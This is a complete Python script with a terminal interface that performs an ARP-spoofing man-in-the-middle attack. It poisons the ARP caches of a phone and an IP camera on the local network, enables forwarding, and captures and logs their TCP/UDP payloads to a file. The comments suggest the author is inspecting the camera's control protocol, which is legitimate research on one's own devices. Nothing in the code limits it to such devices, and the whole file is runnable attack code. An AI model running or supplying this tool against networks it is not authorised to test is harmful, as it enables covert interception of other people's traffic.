#!/Library/Frameworks/Python.framework/Versions/3.12/bin/python3
"""
ARP MITM capture: intercept traffic between phone and camera.
Run with: sudo python3 mitm_capture.py
"""

import os, sys, time, subprocess, signal, threading, curses, collections
from scapy.all import ARP, Ether, sendp, get_if_hwaddr, sniff, srp, IP, TCP, UDP, Raw

IFACE      = "en0"
PHONE_IP   = ""
PHONE_MAC  = ""
CAMERA_IP  = ""
CAMERA_MAC = ""
OUR_MAC    = ""

running   = True
log_lines = collections.deque(maxlen=1000)
log_lock  = threading.Lock()

FIELD_W  = 28
INIT_SEC = 10


# ── ARP ───────────────────────────────────────────────────────────────────────

def spoof_arp(target_ip, target_mac, spoof_ip):
    pkt = Ether(dst=target_mac) / ARP(
        op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip, hwsrc=OUR_MAC
    )
    sendp(pkt, iface=IFACE, verbose=False)


def restore_arp(target_ip, target_mac, real_ip, real_mac):
    pkt = Ether(dst=target_mac) / ARP(
        op=2, pdst=target_ip, hwdst=target_mac, psrc=real_ip, hwsrc=real_mac
    )
    sendp(pkt, iface=IFACE, count=3, verbose=False)


def arp_spoof_loop():
    while running:
        spoof_arp(PHONE_IP, PHONE_MAC, CAMERA_IP)
        spoof_arp(CAMERA_IP, CAMERA_MAC, PHONE_IP)
        time.sleep(2)


def resolve_mac(ip, iface):
    """Resolve MAC for ip: ping to populate ARP cache, then read arp table."""
    # ping to wake up the ARP cache
    subprocess.run(["ping", "-c", "2", "-W", "1000", ip],
                   capture_output=True)
    # read macOS ARP table
    out = subprocess.run(["arp", "-n", ip],
                         capture_output=True, text=True).stdout
    # line looks like: ? (192.168.x.y) at aa:bb:cc:dd:ee:ff on en0 ...
    import re
    m = re.search(r"(([0-9a-f]{1,2}:){5}[0-9a-f]{1,2})", out, re.I)
    if m:
        return m.group(1)
    # fallback: scapy srp
    ans, _ = srp(
        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
        iface=iface, timeout=3, verbose=False,
    )
    if ans:
        return ans[0][1].hwsrc
    raise RuntimeError(f"No ARP reply from {ip}")


def do_cleanup():
    subprocess.run(["sysctl", "-w", "net.inet.ip.forwarding=0"], capture_output=True)
    try:
        restore_arp(PHONE_IP, PHONE_MAC, CAMERA_IP, CAMERA_MAC)
        restore_arp(CAMERA_IP, CAMERA_MAC, PHONE_IP, PHONE_MAC)
    except Exception:
        pass


# ── Packet handler ────────────────────────────────────────────────────────────

def packet_handler(pkt):
    if not pkt.haslayer(IP):
        return
    src, dst = pkt[IP].src, pkt[IP].dst
    if not ({src, dst} & {PHONE_IP, CAMERA_IP}):
        return
    arrow = f"{src} → {dst}"
    lines = []
    if pkt.haslayer(TCP):
        sp, dp = pkt[TCP].sport, pkt[TCP].dport
        fl = str(pkt[TCP].flags)
        if pkt.haslayer(Raw):
            d = bytes(pkt[Raw])
            lines.append(f"TCP {arrow}:{sp}→{dp} [{fl}] {len(d)}B")
            lines.append(f"    hex: {d[:60].hex()}")
            lines.append(f"    txt: {''.join(chr(b) if 32<=b<127 else '.' for b in d[:40])}")
        else:
            lines.append(f"TCP {arrow}:{sp}→{dp} [{fl}] (no payload)")
    elif pkt.haslayer(UDP):
        sp, dp = pkt[UDP].sport, pkt[UDP].dport
        if pkt.haslayer(Raw):
            d = bytes(pkt[Raw])
            lines.append(f"UDP {arrow}:{sp}→{dp} {len(d)}B  {d.hex()}")
    with log_lock:
        log_lines.extend(lines)
        if lines:
            with open("/tmp/mitm_ptz.log", "a") as f:
                f.write("\n".join(lines) + "\n")


# ── TUI: configuration form ───────────────────────────────────────────────────

def run_form(stdscr):
    curses.start_color()
    curses.use_default_colors()
    curses.init_pair(1, curses.COLOR_BLACK, curses.COLOR_CYAN)   # header
    curses.init_pair(2, curses.COLOR_CYAN,  -1)                  # box / labels
    curses.init_pair(3, curses.COLOR_WHITE, curses.COLOR_BLACK)  # field normal
    curses.init_pair(4, curses.COLOR_BLACK, curses.COLOR_WHITE)  # field focused
    curses.init_pair(5, curses.COLOR_BLACK, curses.COLOR_GREEN)  # button normal
    curses.init_pair(6, curses.COLOR_WHITE, curses.COLOR_BLUE)   # button focused
    curses.curs_set(1)
    stdscr.keypad(True)
    stdscr.nodelay(False)

    BTAB   = getattr(curses, 'KEY_BTAB', 353)
    labels = ["Interface", "Phone IP", "Camera IP"]
    values = ["en0",
              os.environ.get("MITM_PHONE_IP",  ""),
              os.environ.get("MITM_CAMERA_IP", "")]
    cursors = [3, len(values[1]), len(values[2])]
    N      = len(labels)
    BUTTON = N
    cur    = 0
    error  = ""

    while True:
        h, w = stdscr.getmaxyx()
        stdscr.erase()

        form_w = FIELD_W + 22
        form_h = N * 2 + 6
        fy = max(1, (h - form_h) // 2)
        fx = max(0, (w - form_w) // 2)

        # Header bar
        title = " ARP MITM Capture — Configuration "
        try:
            stdscr.attron(curses.color_pair(1))
            stdscr.addstr(0, 0, title.center(w)[:w])
            stdscr.attroff(curses.color_pair(1))
        except curses.error:
            pass

        # Box border
        C2 = curses.color_pair(2)
        try:
            stdscr.attron(C2)
            stdscr.addstr(fy, fx, "┌" + "─" * (form_w - 2) + "┐")
            for r in range(fy + 1, fy + form_h - 1):
                stdscr.addstr(r, fx, "│")
                stdscr.addstr(r, fx + form_w - 1, "│")
            stdscr.addstr(fy + form_h - 1, fx, "└" + "─" * (form_w - 2) + "┘")
            stdscr.attroff(C2)
        except curses.error:
            pass

        # Fields
        for i, lbl in enumerate(labels):
            row = fy + 1 + i * 2
            lx  = fx + 2
            vx  = fx + 14
            try:
                stdscr.addstr(row, lx, f"{lbl:>11} :", C2)
                attr = curses.color_pair(4) if i == cur else curses.color_pair(3)
                stdscr.attron(attr)
                stdscr.addstr(row, vx, f" {values[i]:<{FIELD_W}} ")
                stdscr.attroff(attr)
            except curses.error:
                pass
        if cur < N:
            curses.curs_set(1)
            try:
                curses.setsyx(fy + 1 + cur * 2, fx + 15 + cursors[cur])
            except Exception:
                pass
        else:
            curses.curs_set(0)

        # Button
        btn_row = fy + form_h - 3
        btn_txt = "  ▶  Start Capture  "
        bx      = fx + (form_w - len(btn_txt)) // 2
        b_attr  = (curses.color_pair(6) | curses.A_BOLD) if cur == BUTTON else curses.color_pair(5)
        try:
            stdscr.attron(b_attr)
            stdscr.addstr(btn_row, bx, btn_txt)
            stdscr.attroff(b_attr)
        except curses.error:
            pass

        # Error / hint
        if error:
            try:
                stdscr.addstr(fy + form_h - 2, fx + 2,
                               f" {error} "[:form_w - 4], curses.color_pair(1))
            except curses.error:
                pass
        hint = "Tab/↑↓: navigate   type: edit   Enter: confirm   Esc: quit"
        try:
            stdscr.addstr(h - 1, max(0, (w - len(hint)) // 2), hint, curses.A_DIM)
        except curses.error:
            pass

        stdscr.refresh()
        key = stdscr.getch()

        if key == 27:  # Escape
            return None

        if key in (9, curses.KEY_DOWN):       # Tab / ↓
            cur = (cur + 1) % (BUTTON + 1)
        elif key in (BTAB, curses.KEY_UP):    # Shift-Tab / ↑
            cur = (cur - 1) % (BUTTON + 1)
        elif key in (curses.KEY_ENTER, 10, 13):
            error = ""
            if cur == BUTTON:
                missing = [labels[i] for i in range(1, N) if not values[i].strip()]
                if missing:
                    error = f"Required: {', '.join(missing)}"
                else:
                    return {
                        'iface':     values[0].strip() or 'en0',
                        'phone_ip':  values[1].strip(),
                        'camera_ip': values[2].strip(),
                    }
            else:
                cur = (cur + 1) % (BUTTON + 1)
        elif cur < N:
            if key in (curses.KEY_BACKSPACE, 127, 8):
                cp = cursors[cur]
                if cp > 0:
                    v = values[cur]
                    values[cur] = v[:cp - 1] + v[cp:]
                    cursors[cur] -= 1
            elif key == curses.KEY_DC:
                cp = cursors[cur]
                v  = values[cur]
                values[cur] = v[:cp] + v[cp + 1:]
            elif key == curses.KEY_LEFT:
                cursors[cur] = max(0, cursors[cur] - 1)
            elif key == curses.KEY_RIGHT:
                cursors[cur] = min(len(values[cur]), cursors[cur] + 1)
            elif key == curses.KEY_HOME:
                cursors[cur] = 0
            elif key == curses.KEY_END:
                cursors[cur] = len(values[cur])
            elif 32 <= key < 127 and len(values[cur]) < FIELD_W - 1:
                cp = cursors[cur]
                v  = values[cur]
                values[cur] = v[:cp] + chr(key) + v[cp:]
                cursors[cur] += 1


# ── TUI: capture view ─────────────────────────────────────────────────────────

def run_capture(stdscr, config):
    global running, IFACE, PHONE_IP, PHONE_MAC, CAMERA_IP, CAMERA_MAC, OUR_MAC

    IFACE     = config['iface']
    PHONE_IP  = config['phone_ip']
    CAMERA_IP = config['camera_ip']
    OUR_MAC   = get_if_hwaddr(IFACE)

    # Resolve MACs before entering curses capture loop
    curses.endwin()
    print(f"Resolving MACs on {IFACE}…")
    try:
        PHONE_MAC  = resolve_mac(PHONE_IP,  IFACE)
        print(f"  phone  {PHONE_IP}  →  {PHONE_MAC}")
        CAMERA_MAC = resolve_mac(CAMERA_IP, IFACE)
        print(f"  camera {CAMERA_IP}  →  {CAMERA_MAC}")
    except RuntimeError as e:
        print(f"Error: {e}")
        sys.exit(1)
    time.sleep(0.5)

    curses.start_color()
    curses.use_default_colors()
    curses.init_pair(1, curses.COLOR_BLACK,   curses.COLOR_CYAN)   # header / footer
    curses.init_pair(2, curses.COLOR_GREEN,   -1)                  # progress / status
    curses.init_pair(3, curses.COLOR_CYAN,    -1)                  # separator
    curses.init_pair(4, curses.COLOR_YELLOW,  -1)                  # TCP
    curses.init_pair(5, curses.COLOR_MAGENTA, -1)                  # UDP
    curses.curs_set(0)
    stdscr.keypad(True)
    stdscr.nodelay(True)
    stdscr.timeout(100)

    subprocess.run(["sysctl", "-w", "net.inet.ip.forwarding=1"],
                   check=True, capture_output=True)

    threading.Thread(target=arp_spoof_loop, daemon=True).start()
    threading.Thread(
        target=lambda: sniff(
            iface=IFACE,
            filter=f"host {PHONE_IP} or host {CAMERA_IP}",
            prn=packet_handler,
            store=False,
            stop_filter=lambda _: not running,
        ),
        daemon=True,
    ).start()

    t0     = time.time()
    scroll = 0
    follow = True

    while running:
        h, w    = stdscr.getmaxyx()
        elapsed = time.time() - t0
        stdscr.erase()

        C_HDR = curses.color_pair(1)
        C_GRN = curses.color_pair(2)
        C_CYN = curses.color_pair(3)

        # Row 0 — header
        hdr = f"  {IFACE}  │  {PHONE_IP} ({PHONE_MAC}) ↔ {CAMERA_IP} ({CAMERA_MAC})  "
        try:
            stdscr.attron(C_HDR)
            stdscr.addstr(0, 0, hdr.ljust(w)[:w])
            stdscr.attroff(C_HDR)
        except curses.error:
            pass

        # Row 1 — progress bar (first 10 s) then live status
        if elapsed < INIT_SEC:
            pct    = elapsed / INIT_SEC
            bar_w  = max(4, w - 32)
            filled = int(bar_w * pct)
            bar    = "█" * filled + "░" * (bar_w - filled)
            remain = INIT_SEC - int(elapsed)
            line   = f"  ARP warm-up  [{bar}]  {remain:2d}s  "
            try:
                stdscr.attron(C_GRN)
                stdscr.addstr(1, 0, line[:w])
                stdscr.attroff(C_GRN)
            except curses.error:
                pass
        else:
            with log_lock:
                n = len(log_lines)
            try:
                stdscr.attron(C_GRN | curses.A_BOLD)
                stdscr.addstr(1, 0, f"  ● Capturing — {n} log entries".ljust(w)[:w])
                stdscr.attroff(C_GRN | curses.A_BOLD)
            except curses.error:
                pass

        # Row 2 — separator
        try:
            stdscr.addstr(2, 0, "─" * (w - 1), C_CYN)
        except curses.error:
            pass

        # Rows 3..(h-2) — scrollable log
        log_h = h - 4
        with log_lock:
            lines = list(log_lines)
        total  = len(lines)
        max_sc = max(0, total - log_h)
        if follow:
            scroll = max_sc
        scroll = max(0, min(scroll, max_sc))

        for i, line in enumerate(lines[scroll:scroll + log_h]):
            if   line.startswith("TCP"):  attr = curses.color_pair(4)
            elif line.startswith("UDP"):  attr = curses.color_pair(5)
            elif line.startswith("    "): attr = curses.A_DIM
            else:                         attr = 0
            try:
                stdscr.addstr(3 + i, 0, line[:w - 1], attr)
            except curses.error:
                pass

        # Row h-1 — footer
        si   = f"{scroll+1}-{min(scroll+log_h, total)}/{total}" if total else "0/0"
        fol  = "↓follow" if follow else "scroll "
        foot = f"  ↑↓ PgUp PgDn: scroll   End: follow   q: quit   [{fol}] {si}  "
        try:
            stdscr.attron(C_HDR)
            stdscr.addstr(h - 1, 0, foot.ljust(w)[:w])
            stdscr.attroff(C_HDR)
        except curses.error:
            pass

        stdscr.refresh()

        key = stdscr.getch()
        if key in (ord('q'), 3):
            running = False
        elif key == curses.KEY_RESIZE:
            curses.update_lines_cols()
        elif key == curses.KEY_DOWN:
            follow = False;  scroll = min(scroll + 1, max_sc)
        elif key == curses.KEY_UP:
            follow = False;  scroll = max(0, scroll - 1)
        elif key == curses.KEY_NPAGE:
            follow = False;  scroll = min(scroll + log_h, max_sc)
        elif key == curses.KEY_PPAGE:
            follow = False;  scroll = max(0, scroll - log_h)
        elif key == curses.KEY_END:
            follow = True
        elif key == curses.KEY_HOME:
            follow = False;  scroll = 0


# ── Entry point ───────────────────────────────────────────────────────────────

def _stop(*_):
    global running
    running = False


def main():
    global running

    if os.geteuid() != 0:
        print("Run with: sudo python3 mitm_capture.py")
        sys.exit(1)

    config = curses.wrapper(run_form)
    if config is None:
        print("Aborted.")
        sys.exit(0)

    running = True
    signal.signal(signal.SIGINT,  _stop)
    signal.signal(signal.SIGTERM, _stop)

    try:
        curses.wrapper(lambda s: run_capture(s, config))
    finally:
        running = False
        print("Restoring ARP tables… ", end="", flush=True)
        do_cleanup()
        print("done.")


if __name__ == "__main__":
    main()
